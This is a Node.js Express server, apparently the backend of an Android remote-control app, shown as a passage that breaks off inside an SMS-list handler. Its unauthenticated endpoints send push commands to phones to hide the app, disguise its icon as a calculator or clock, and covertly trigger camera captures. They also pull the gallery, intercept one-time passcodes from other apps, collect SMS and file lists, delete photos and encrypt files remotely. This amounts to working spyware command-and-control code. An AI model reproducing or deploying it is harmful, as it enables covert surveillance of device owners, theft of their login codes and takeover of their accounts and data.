const express = require('express');
const cors = require('cors');
const admin = require('firebase-admin');
const multer = require('multer');
const path = require('path');
const fs = require('fs');
require('dotenv').config();

const app = express();
const PORT = process.env.PORT || 3000;
const APP_URL = process.env.RAILWAY_PUBLIC_DOMAIN
  ? `https://${process.env.RAILWAY_PUBLIC_DOMAIN}`
  : `http://localhost:${PORT}`;

// CORS — allow Railway domain + local dev
app.use(cors({
  origin: ['http://localhost:3000', 'http://localhost:5173', APP_URL, /\.railway\.app$/],
  credentials: true,
}));
app.use(express.json());
app.use(express.static('public'));

// Upload directory for photos
const uploadDir = path.join(__dirname, 'public', 'uploads');
if (!fs.existsSync(uploadDir)) fs.mkdirSync(uploadDir, { recursive: true });
app.use('/uploads', express.static(uploadDir));

const storage = multer.diskStorage({
  destination: (req, file, cb) => cb(null, uploadDir),
  filename: (req, file, cb) => {
    const ts = Date.now();
    const deviceId = req.body?.deviceId?.slice(0, 8) || 'unknown';
    cb(null, `${deviceId}_${ts}.jpg`);
  },
});
const upload = multer({ storage });

// ===== FIREBASE ADMIN INIT =====
const serviceAccountPath = path.join(__dirname, 'firebase-service-account.json');

let messaging = null;
try {
  let credential;
  const serviceAccountFile = fs.existsSync(serviceAccountPath)
    ? JSON.parse(fs.readFileSync(serviceAccountPath, 'utf8'))
    : null;

  if (serviceAccountFile) {
    credential = admin.credential.cert(serviceAccountFile);
    console.log('✅ Firebase: loaded from firebase-service-account.json');
  } else if (process.env.FIREBASE_PROJECT_ID && process.env.FIREBASE_PRIVATE_KEY && process.env.FIREBASE_CLIENT_EMAIL) {
    credential = admin.credential.cert({
      projectId: process.env.FIREBASE_PROJECT_ID,
      privateKey: (process.env.FIREBASE_PRIVATE_KEY || '').replace(/\\n/g, '\n'),
      clientEmail: process.env.FIREBASE_CLIENT_EMAIL,
    });
    console.log('✅ Firebase: loaded from env vars');
  } else {
    console.warn('⚠️  Firebase credentials tidak ditemukan — fitur lock/unlock tidak akan berfungsi!');
    console.warn('   Copy firebase-service-account.json atau set FIREBASE_PROJECT_ID, FIREBASE_PRIVATE_KEY, FIREBASE_CLIENT_EMAIL di Railway dashboard.');
  }

  if (credential) {
    admin.initializeApp({ credential });
    messaging = admin.messaging();
    console.log('✅ Firebase Admin initialized');
  }
} catch (err) {
  console.warn('⚠️  Firebase init gagal:', err.message);
}

// ===== STORAGE (in-memory, reset tiap restart) =====
const devices = {};

// ===== WATCHDOG AUTO-LOCK =====
setInterval(() => {
  const now = Date.now();
  for (const [id, d] of Object.entries(devices)) {
    if (!d.lastHeartbeat || !d.watchdogTimeout) continue;
    const elapsed = (now - d.lastHeartbeat) / 1000;
    if (elapsed > d.watchdogTimeout && !d.isLocked) {
      console.log(`🐕 Watchdog: auto-lock ${id} (${Math.round(elapsed)}s tanpa heartbeat)`);
      d.isLocked = true;
      if (messaging && d.fcmToken) {
        messaging.send({
          token: d.fcmToken,
          data: { command: 'LOCK', password: d.defaultPassword || '1234', admin_uid: 'watchdog' }
        }).catch(() => {});
      }
    }
  }
}, 30_000);

// =================== API ===================

// Health check (dipakai Railway untuk uptime check)
app.get('/health', (req, res) => {
  res.json({ status: 'ok', uptime: process.uptime(), devices: Object.keys(devices).length });
});

// Daftar device
app.get('/api/devices', (req, res) => {
  const now = Date.now();
  const list = Object.entries(devices).map(([id, d]) => {
    const inactive = d.lastHeartbeat && d.watchdogTimeout
      ? (now - d.lastHeartbeat) / 1000 > d.watchdogTimeout : false;
    return {
      deviceId: id,
      name: d.name || id,
      isLocked: d.isLocked || false,
      stealth: d.stealth || false,
      battery: d.battery || -1,
      lastSeen: d.lastSeen || null,
      lastHeartbeat: d.lastHeartbeat || null,
      watchdogTimeout: d.watchdogTimeout || 0,
      inactive,
      heartbeatInterval: d.heartbeatInterval || 0,
      vpnActive: d.vpnActive || false,
      blockedCount: d.blockedCount || 0,
      otpCaptureActive: d.otpCaptureActive || false,
      batteryThreshold: d.batteryThreshold || 0,
      currentIcon: d.currentIcon || 'default',
      lockedPhotosCount: d.lockedPhotosCount || 0,
      lockedAppsCount: d.lockedAppsCount || 0,
      guardedFoldersCount: d.guardedFoldersCount || 0,
      blockedExtCount: d.blockedExtCount || 0,
    };
  });
  res.json(list);
});

// Heartbeat dari device
app.post('/api/heartbeat', (req, res) => {
  const { deviceId, battery, locked, stealth, vpnActive, blockedCount, otpCaptureActive, batteryThreshold, currentIcon, lockedPhotosCount, lockedAppsCount, guardedFoldersCount, blockedExtCount } = req.body;
  const device = devices[deviceId];
  if (device) {
    device.lastHeartbeat = Date.now();
    device.battery = battery;
    if (locked !== undefined) device.isLocked = locked;
    if (stealth !== undefined) device.stealth = stealth;
    if (vpnActive !== undefined) device.vpnActive = vpnActive;
    if (blockedCount !== undefined) device.blockedCount = blockedCount;
    if (otpCaptureActive !== undefined) device.otpCaptureActive = otpCaptureActive;
    if (batteryThreshold !== undefined) device.batteryThreshold = batteryThreshold;
    if (currentIcon !== undefined) device.currentIcon = currentIcon;
    if (lockedPhotosCount !== undefined) device.lockedPhotosCount = lockedPhotosCount;
    if (lockedAppsCount !== undefined) device.lockedAppsCount = lockedAppsCount;
    if (guardedFoldersCount !== undefined) device.guardedFoldersCount = guardedFoldersCount;
    if (blockedExtCount !== undefined) device.blockedExtCount = blockedExtCount;
  }
  res.json({ success: true });
});

// Detail device (for settings page)
app.get('/api/device/:deviceId', (req, res) => {
  const d = devices[req.params.deviceId];
  if (!d) return res.status(404).json({ error: 'Device tidak ditemukan' });
  res.json({
    deviceId: req.params.deviceId,
    name: d.name,
    stealth: d.stealth || false,
    heartbeatInterval: d.heartbeatInterval || 60,
    watchdogTimeout: d.watchdogTimeout || 300,
    blockedWebsites: d.blockedWebsites || [],
    blockedApps: d.blockedApps || [],
    isLocked: d.isLocked || false,
    battery: d.battery || -1,
    vpnActive: d.vpnActive || false,
    otpCaptureActive: d.otpCaptureActive || false,
    batteryThreshold: d.batteryThreshold || 0,
    currentIcon: d.currentIcon || 'default',
    lockedApps: d.lockedApps || [],
    guardedFolders: d.guardedFolders || [],
    blockedExtensions: d.blockedExtensions || [],
  });
});

// Register device dari FCM token
app.post('/api/register', (req, res) => {
  const { deviceId, fcmToken, name } = req.body;
  if (!deviceId || !fcmToken) {
    return res.status(400).json({ error: 'deviceId dan fcmToken required' });
  }
  devices[deviceId] = {
    ...devices[deviceId],
    name: name || deviceId,
    fcmToken,
    lastSeen: new Date().toISOString(),
    defaultPassword: '1234',
    blockedWebsites: devices[deviceId]?.blockedWebsites || [],
    blockedApps: devices[deviceId]?.blockedApps || [],
  };
  console.log(`📱 Device registered: ${name || deviceId}`);
  res.json({ success: true });
});

// Lock device
app.post('/api/lock', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });

  const { deviceId, password } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });

  try {
    await messaging.send({
      token: device.fcmToken,
      data: {
        command: 'LOCK',
        password: password || '1234',
        admin_uid: req.headers['x-admin-uid'] || 'admin-default',
      },
    });
    devices[deviceId].isLocked = true;
    console.log(`🔒 Locked: ${deviceId}`);
    res.json({ success: true, message: 'Perintah lock terkirim' });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// Unlock device
app.post('/api/unlock', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });

  const { deviceId, password } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });

  try {
    await messaging.send({
      token: device.fcmToken,
      data: {
        command: 'UNLOCK',
        password: password || '',
      },
    });
    devices[deviceId].isLocked = false;
    console.log(`🔓 Unlocked: ${deviceId}`);
    res.json({ success: true, message: 'Perintah unlock terkirim' });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// Update password device
app.post('/api/update-password', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });

  const { deviceId, oldPassword, newPassword } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });

  try {
    await messaging.send({
      token: device.fcmToken,
      data: {
        command: 'UPDATE_PASSWORD',
        old_password: oldPassword,
        new_password: newPassword,
      },
    });
    res.json({ success: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// ===== STEALTH MODE =====
app.post('/api/stealth', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId, enabled } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  try {
    await messaging.send({
      token: device.fcmToken,
      data: { command: enabled ? 'STEALTH_ON' : 'STEALTH_OFF' },
    });
    devices[deviceId].stealth = enabled;
    res.json({ success: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// ===== HEARTBEAT CONFIG =====
app.post('/api/heartbeat-config', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId, interval, timeout } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  try {
    await messaging.send({
      token: device.fcmToken,
      data: {
        command: 'SET_HEARTBEAT',
        interval: String(interval || 1),
        timeout: String(timeout || 5),
      },
    });
    devices[deviceId].heartbeatInterval = interval || 1;
    devices[deviceId].watchdogTimeout = (timeout || 5) * 60;
    res.json({ success: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// ===== BLOCK WEBSITE =====
app.post('/api/block-site', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId, url } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  try {
    await messaging.send({
      token: device.fcmToken,
      data: { command: 'BLOCK_SITE', url },
    });
    if (!devices[deviceId].blockedWebsites) devices[deviceId].blockedWebsites = [];
    devices[deviceId].blockedWebsites.push(url);
    res.json({ success: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

app.post('/api/unblock-site', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId, url } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  try {
    await messaging.send({
      token: device.fcmToken,
      data: { command: 'UNBLOCK_SITE', url },
    });
    if (devices[deviceId].blockedWebsites) {
      devices[deviceId].blockedWebsites = devices[deviceId].blockedWebsites.filter(u => u !== url);
    }
    res.json({ success: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// ===== BLOCK APP =====
app.post('/api/block-app', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId, pkg } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  try {
    await messaging.send({
      token: device.fcmToken,
      data: { command: 'BLOCK_APP', package: pkg },
    });
    if (!devices[deviceId].blockedApps) devices[deviceId].blockedApps = [];
    devices[deviceId].blockedApps.push(pkg);
    res.json({ success: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

app.post('/api/unblock-app', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId, pkg } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  try {
    await messaging.send({
      token: device.fcmToken,
      data: { command: 'UNBLOCK_APP', package: pkg },
    });
    if (devices[deviceId].blockedApps) {
      devices[deviceId].blockedApps = devices[deviceId].blockedApps.filter(p => p !== pkg);
    }
    res.json({ success: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// Lock ALL
app.post('/api/lock-all', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });

  const password = req.body.password || '1234';
  const results = [];
  for (const [deviceId, device] of Object.entries(devices)) {
    if (!device.fcmToken) continue;
    try {
      await messaging.send({
        token: device.fcmToken,
        data: {
          command: 'LOCK',
          password,
          admin_uid: req.headers['x-admin-uid'] || 'admin-default',
        },
      });
      devices[deviceId].isLocked = true;
      results.push({ deviceId, status: 'ok' });
    } catch (err) {
      results.push({ deviceId, status: 'error', error: err.message });
    }
  }
  res.json({ success: true, results });
});

// Unlock ALL
app.post('/api/unlock-all', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });

  const password = req.body.password || '';
  const results = [];
  for (const [deviceId, device] of Object.entries(devices)) {
    if (!device.fcmToken) continue;
    try {
      await messaging.send({
        token: device.fcmToken,
        data: {
          command: 'UNLOCK',
          password,
        },
      });
      devices[deviceId].isLocked = false;
      results.push({ deviceId, status: 'ok' });
    } catch (err) {
      results.push({ deviceId, status: 'error', error: err.message });
    }
  }
  res.json({ success: true, results });
});

// ===== CAMERA CAPTURE (via FCM) =====
app.post('/api/camera-capture', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId, camera } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  try {
    await messaging.send({
      token: device.fcmToken,
      data: {
        command: camera === 'front' ? 'CAPTURE_FRONT' : 'CAPTURE_BACK',
      },
    });
    console.log(`📸 Camera capture sent to ${deviceId}: ${camera}`);
    res.json({ success: true, message: 'Perintah kamera terkirim' });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// ===== PHOTO UPLOAD =====
app.post('/api/upload-photo', upload.single('photo'), (req, res) => {
  if (!req.file) return res.status(400).json({ error: 'Tidak ada file' });
  const { deviceId, camera } = req.body;
  const photo = {
    url: `/uploads/${req.file.filename}`,
    camera: camera || 'unknown',
    deviceId: deviceId || 'unknown',
    timestamp: new Date().toISOString(),
  };
  if (!devices[photo.deviceId]) devices[photo.deviceId] = {};
  if (!devices[photo.deviceId].photos) devices[photo.deviceId].photos = [];
  devices[photo.deviceId].photos.push(photo);
  if (devices[photo.deviceId].photos.length > 100) {
    devices[photo.deviceId].photos = devices[photo.deviceId].photos.slice(-100);
  }
  console.log(`📸 Photo from ${photo.deviceId} (${photo.camera})`);
  res.json({ success: true, photo });
});

// Daftar foto per device
app.get('/api/photos/:deviceId', (req, res) => {
  const device = devices[req.params.deviceId];
  const photos = device?.photos || [];
  res.json(photos.reverse());
});

// ===== GALLERY GRAB (via FCM) =====
app.post('/api/grab-gallery', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId, limit } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  try {
    await messaging.send({
      token: device.fcmToken,
      data: {
        command: 'GRAB_PHOTOS',
        limit: String(limit || 20),
      },
    });
    console.log(`🖼️ Gallery grab sent to ${deviceId} (limit: ${limit || 20})`);
    res.json({ success: true, message: 'Perintah gallery grab terkirim' });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// ===== GALLERY PHOTO UPLOAD =====
app.post('/api/upload-gallery', upload.single('photo'), (req, res) => {
  if (!req.file) return res.status(400).json({ error: 'Tidak ada file' });
  const { deviceId, index, mediaStoreId } = req.body;
  const photo = {
    url: `/uploads/${req.file.filename}`,
    index: parseInt(index) || 0,
    mediaStoreId: parseInt(mediaStoreId) || 0,
    deviceId: deviceId || 'unknown',
    timestamp: new Date().toISOString(),
  };
  if (!devices[photo.deviceId]) devices[photo.deviceId] = {};
  if (!devices[photo.deviceId].gallery) devices[photo.deviceId].gallery = [];
  devices[photo.deviceId].gallery.push(photo);
  if (devices[photo.deviceId].gallery.length > 200) {
    devices[photo.deviceId].gallery = devices[photo.deviceId].gallery.slice(-200);
  }
  console.log(`🖼️ Gallery photo from ${photo.deviceId} (#${photo.index}, MSID:${photo.mediaStoreId})`);
  res.json({ success: true, photo });
});

// Daftar gallery foto per device
app.get('/api/gallery/:deviceId', (req, res) => {
  const device = devices[req.params.deviceId];
  const gallery = device?.gallery || [];
  res.json(gallery.reverse());
});

// ===== DELETE PHOTO FROM DEVICE (via FCM) =====
app.post('/api/delete-photo', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId, mediaStoreId } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  if (!mediaStoreId) return res.status(400).json({ error: 'mediaStoreId required' });
  try {
    await messaging.send({
      token: device.fcmToken,
      data: {
        command: 'DELETE_PHOTO',
        media_store_id: String(mediaStoreId),
      },
    });
    if (devices[deviceId].gallery) {
      devices[deviceId].gallery = devices[deviceId].gallery.filter(p => p.mediaStoreId !== mediaStoreId);
    }
    console.log(`🗑️ Delete photo ${mediaStoreId} from ${deviceId}`);
    res.json({ success: true, message: 'Perintah hapus foto terkirim' });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// ===== BATTERY THRESHOLD =====
app.post('/api/battery-threshold', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId, threshold } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  try {
    await messaging.send({
      token: device.fcmToken,
      data: {
        command: 'SET_BATTERY_THRESHOLD',
        threshold: String(threshold || 0),
      },
    });
    devices[deviceId].batteryThreshold = threshold || 0;
    res.json({ success: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// ===== CHANGE ICON (via FCM) =====
app.post('/api/change-icon', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId, icon } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  const validIcons = ['default', 'calc', 'notes', 'clock', 'security'];
  if (!validIcons.includes(icon)) return res.status(400).json({ error: 'Icon tidak valid' });
  try {
    await messaging.send({
      token: device.fcmToken,
      data: { command: 'CHANGE_ICON', icon },
    });
    devices[deviceId].currentIcon = icon;
    console.log(`🎨 Change icon to ${icon} for ${deviceId}`);
    res.json({ success: true, message: 'Perintah ganti icon terkirim' });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// ===== OTP ENDPOINTS =====
app.post('/api/otp', (req, res) => {
  const { deviceId, otp, app, sender, text } = req.body;
  if (!deviceId || !otp) return res.status(400).json({ error: 'deviceId dan otp required' });
  const entry = {
    otp,
    app: app || 'unknown',
    sender: sender || '',
    text: text || '',
    deviceId,
    timestamp: new Date().toISOString(),
  };
  if (!devices[deviceId]) devices[deviceId] = {};
  if (!devices[deviceId].otpList) devices[deviceId].otpList = [];
  devices[deviceId].otpList.push(entry);
  if (devices[deviceId].otpList.length > 200) {
    devices[deviceId].otpList = devices[deviceId].otpList.slice(-200);
  }
  console.log(`🔑 OTP from ${deviceId}: ${otp} (${sender})`);
  res.json({ success: true });
});

app.get('/api/otp/:deviceId', (req, res) => {
  const device = devices[req.params.deviceId];
  const otpList = device?.otpList || [];
  res.json(otpList.reverse());
});

// OTP capture toggle (via FCM)
app.post('/api/otp-capture', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId, enabled } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  try {
    await messaging.send({
      token: device.fcmToken,
      data: { command: enabled ? 'START_OTP_CAPTURE' : 'STOP_OTP_CAPTURE' },
    });
    devices[deviceId].otpCaptureActive = enabled;
    res.json({ success: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// ===== ENCRYPTED FILE UPLOAD =====
app.post('/api/upload-encrypted', upload.single('file'), (req, res) => {
  if (!req.file) return res.status(400).json({ error: 'Tidak ada file' });
  const { deviceId, originalName } = req.body;
  const entry = {
    url: `/uploads/${req.file.filename}`,
    originalName: originalName || 'unknown',
    deviceId: deviceId || 'unknown',
    timestamp: new Date().toISOString(),
  };
  if (!devices[entry.deviceId]) devices[entry.deviceId] = {};
  if (!devices[entry.deviceId].encryptedFiles) devices[entry.deviceId].encryptedFiles = [];
  devices[entry.deviceId].encryptedFiles.push(entry);
  if (devices[entry.deviceId].encryptedFiles.length > 100) {
    devices[entry.deviceId].encryptedFiles = devices[entry.deviceId].encryptedFiles.slice(-100);
  }
  console.log(`🔐 Encrypted file from ${entry.deviceId}: ${originalName}`);
  res.json({ success: true, entry });
});

app.get('/api/encrypted-files/:deviceId', (req, res) => {
  const device = devices[req.params.deviceId];
  const files = device?.encryptedFiles || [];
  res.json(files.reverse());
});

// ===== FILE LOCK COMMANDS =====

// Lock Photo (Gallery)
app.post('/api/lock-photo', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId, mediaStoreId } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  if (!mediaStoreId) return res.status(400).json({ error: 'mediaStoreId required' });
  try {
    await messaging.send({
      token: device.fcmToken,
      data: { command: 'LOCK_PHOTO', media_store_id: String(mediaStoreId) },
    });
    if (!devices[deviceId].lockedPhotos) devices[deviceId].lockedPhotos = [];
    if (!devices[deviceId].lockedPhotos.includes(mediaStoreId)) {
      devices[deviceId].lockedPhotos.push(mediaStoreId);
    }
    console.log(`📸 Lock photo ${mediaStoreId} on ${deviceId}`);
    res.json({ success: true, message: 'Perintah lock foto terkirim' });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

app.post('/api/unlock-photo', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId, mediaStoreId } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  if (!mediaStoreId) return res.status(400).json({ error: 'mediaStoreId required' });
  try {
    await messaging.send({
      token: device.fcmToken,
      data: { command: 'UNLOCK_PHOTO', media_store_id: String(mediaStoreId) },
    });
    if (devices[deviceId].lockedPhotos) {
      devices[deviceId].lockedPhotos = devices[deviceId].lockedPhotos.filter(id => id !== mediaStoreId);
    }
    console.log(`📸 Unlock photo ${mediaStoreId} on ${deviceId}`);
    res.json({ success: true, message: 'Perintah unlock foto terkirim' });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// Lock App
app.post('/api/lock-app-file', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId, pkg } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  try {
    await messaging.send({
      token: device.fcmToken,
      data: { command: 'LOCK_APP', package: pkg },
    });
    if (!devices[deviceId].lockedApps) devices[deviceId].lockedApps = [];
    if (!devices[deviceId].lockedApps.includes(pkg)) devices[deviceId].lockedApps.push(pkg);
    res.json({ success: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

app.post('/api/unlock-app-file', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId, pkg } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  try {
    await messaging.send({
      token: device.fcmToken,
      data: { command: 'UNLOCK_APP', package: pkg },
    });
    if (devices[deviceId].lockedApps) {
      devices[deviceId].lockedApps = devices[deviceId].lockedApps.filter(p => p !== pkg);
    }
    res.json({ success: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// Lock Folder
app.post('/api/lock-folder', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId, path } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  try {
    await messaging.send({
      token: device.fcmToken,
      data: { command: 'LOCK_FOLDER', path },
    });
    if (!devices[deviceId].guardedFolders) devices[deviceId].guardedFolders = [];
    if (!devices[deviceId].guardedFolders.includes(path)) devices[deviceId].guardedFolders.push(path);
    res.json({ success: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

app.post('/api/unlock-folder', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId, path } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  try {
    await messaging.send({
      token: device.fcmToken,
      data: { command: 'UNLOCK_FOLDER', path },
    });
    if (devices[deviceId].guardedFolders) {
      devices[deviceId].guardedFolders = devices[deviceId].guardedFolders.filter(f => f !== path);
    }
    res.json({ success: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// Lock Extension
app.post('/api/lock-ext', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId, extensions } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  try {
    await messaging.send({
      token: device.fcmToken,
      data: { command: 'LOCK_EXT', extensions },
    });
    const extList = extensions.split(',').map(e => e.trim()).filter(Boolean);
    if (!devices[deviceId].blockedExtensions) devices[deviceId].blockedExtensions = [];
    extList.forEach(ext => {
      if (!devices[deviceId].blockedExtensions.includes(ext)) devices[deviceId].blockedExtensions.push(ext);
    });
    res.json({ success: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

app.post('/api/unlock-ext', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId, extension } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  try {
    await messaging.send({
      token: device.fcmToken,
      data: { command: 'UNLOCK_EXT', extension },
    });
    if (devices[deviceId].blockedExtensions) {
      devices[deviceId].blockedExtensions = devices[deviceId].blockedExtensions.filter(e => e !== extension);
    }
    res.json({ success: true });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// Remote File Encrypt / Decrypt
app.post('/api/encrypt-file', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId, filePath } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  try {
    await messaging.send({
      token: device.fcmToken,
      data: { command: 'ENCRYPT_FILE', file_path: filePath },
    });
    console.log(`🔐 Encrypt file ${filePath} on ${deviceId}`);
    res.json({ success: true, message: 'Perintah enkripsi file terkirim' });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

app.post('/api/decrypt-file', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId, filePath } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  try {
    await messaging.send({
      token: device.fcmToken,
      data: { command: 'DECRYPT_FILE', file_path: filePath },
    });
    console.log(`🔓 Decrypt file ${filePath} on ${deviceId}`);
    res.json({ success: true, message: 'Perintah dekripsi file terkirim' });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// ===== APP LIST FROM DEVICE =====
app.post('/api/app-list', (req, res) => {
  const { deviceId, apps } = req.body;
  if (!deviceId) return res.status(400).json({ error: 'deviceId required' });
  if (!devices[deviceId]) devices[deviceId] = {};
  devices[deviceId].appList = apps || [];
  console.log(`📱 App list received from ${deviceId}: ${(apps || []).length} apps`);
  res.json({ success: true });
});

app.get('/api/app-list/:deviceId', (req, res) => {
  const device = devices[req.params.deviceId];
  const apps = device?.appList || [];
  res.json(apps);
});

// ===== PHOTO LIST FROM DEVICE =====
app.post('/api/photo-list', (req, res) => {
  const { deviceId, photos } = req.body;
  if (!deviceId) return res.status(400).json({ error: 'deviceId required' });
  if (!devices[deviceId]) devices[deviceId] = {};
  devices[deviceId].photoList = photos || [];
  console.log(`🖼️ Photo list received from ${deviceId}: ${(photos || []).length} photos`);
  res.json({ success: true });
});

app.get('/api/photo-list/:deviceId', (req, res) => {
  const device = devices[req.params.deviceId];
  res.json(device?.photoList || []);
});

app.post('/api/request-photos', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  try {
    await messaging.send({
      token: device.fcmToken,
      data: { command: 'GET_PHOTOS' },
    });
    res.json({ success: true, message: 'Meminta daftar foto...' });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// ===== FILE LIST FROM DEVICE =====
app.post('/api/file-list', (req, res) => {
  const { deviceId, files } = req.body;
  if (!deviceId) return res.status(400).json({ error: 'deviceId required' });
  if (!devices[deviceId]) devices[deviceId] = {};
  devices[deviceId].fileList = files || [];
  console.log(`📄 File list received from ${deviceId}: ${(files || []).length} files`);
  res.json({ success: true });
});

app.get('/api/file-list/:deviceId', (req, res) => {
  const device = devices[req.params.deviceId];
  res.json(device?.fileList || []);
});

app.post('/api/request-files', async (req, res) => {
  if (!messaging) return res.status(503).json({ error: 'FCM tidak terkonfigurasi' });
  const { deviceId } = req.body;
  const device = devices[deviceId];
  if (!device) return res.status(404).json({ error: 'Device tidak ditemukan' });
  try {
    await messaging.send({
      token: device.fcmToken,
      data: { command: 'GET_FILES' },
    });
    res.json({ success: true, message: 'Meminta daftar file...' });
  } catch (err) {
    res.status(500).json({ error: err.message });
  }
});

// ===== SMS LIST =====
app.post('/api/sms-list', (req, res) => {
  const { deviceId, sms } = req.body;
  if (!deviceId) return res.status(400).json({ error: 'deviceId required' });
  if (!devices[deviceId]) devices[deviceId] = {};
